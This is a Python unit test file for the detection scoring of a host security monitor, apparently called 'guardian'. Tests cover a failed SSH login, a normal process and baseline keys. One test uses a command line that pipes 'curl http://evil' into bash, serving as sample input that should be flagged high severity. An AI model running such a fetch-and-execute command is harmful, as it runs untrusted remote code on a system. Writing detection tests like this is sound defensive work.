"""Unit tests for detection scoring and baseline keys."""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from guardian.models import SecurityEvent
from guardian.detection import score_event, baseline_key


class FakeMemory:
    def __init__(self):
        self._counts = {}

    def baseline_observe(self, key, timestamp, metadata=None):
        self._counts[key] = self._counts.get(key, 0) + 1

    def baseline_count(self, key):
        return self._counts.get(key, 0)

    def is_anomalous(self, key, min_observations=20):
        return self.baseline_count(key) < min_observations

    def record_auth_failure(self, source_ip, username, timestamp, window_seconds=3600):
        k = f"{source_ip}:{username or ''}"
        self._counts[k] = self._counts.get(k, 0) + 1
        return self._counts[k]


def test_suspicious_curl_pipe_bash():
    e = SecurityEvent(
        source="system",
        event_type="process_observed",
        data={
            "name": "bash",
            "cmdline": ["curl", "http://evil", "|", "bash"],
            "exe": "/tmp/x",
            "username": "user",
        },
        summary="test",
    )
    mem = FakeMemory()
    e = score_event(e, memory=mem, detection_cfg={"baseline_learning": True, "baseline_min_observations": 20})
    assert e.score >= 80
    assert e.severity == "high"
    assert "suspicious command pattern" in e.summary


def test_auth_failed_password():
    e = SecurityEvent(
        source="auth_log",
        event_type="auth_log_line",
        data={"line": "Failed password for root from 1.2.3.4 port 22 ssh2"},
        summary="auth",
    )
    mem = FakeMemory()
    e = score_event(e, memory=mem, detection_cfg={})
    assert e.score >= 30
    assert "failed authentication" in e.summary.lower() or "failed" in e.summary.lower()


def test_baseline_key_process():
    e = SecurityEvent(
        source="system",
        event_type="process_observed",
        data={"name": "nginx", "exe": "/usr/sbin/nginx"},
    )
    key = baseline_key(e)
    assert key == "process:nginx:/usr/sbin/nginx"


def test_low_score_normal_process():
    e = SecurityEvent(
        source="system",
        event_type="process_observed",
        data={
            "name": "python3",
            "cmdline": ["python3", "app.py"],
            "exe": "/usr/bin/python3",
            "username": "user",
        },
        summary="normal",
    )
    # Disable baseline so we don't get anomaly boost
    e = score_event(e, memory=None, detection_cfg={"baseline_learning": False})
    assert e.score < 50
    assert e.severity in ("info", "low")


if __name__ == "__main__":
    test_suspicious_curl_pipe_bash()
    test_auth_failed_password()
    test_baseline_key_process()
    test_low_score_normal_process()
    print("All detection tests passed")
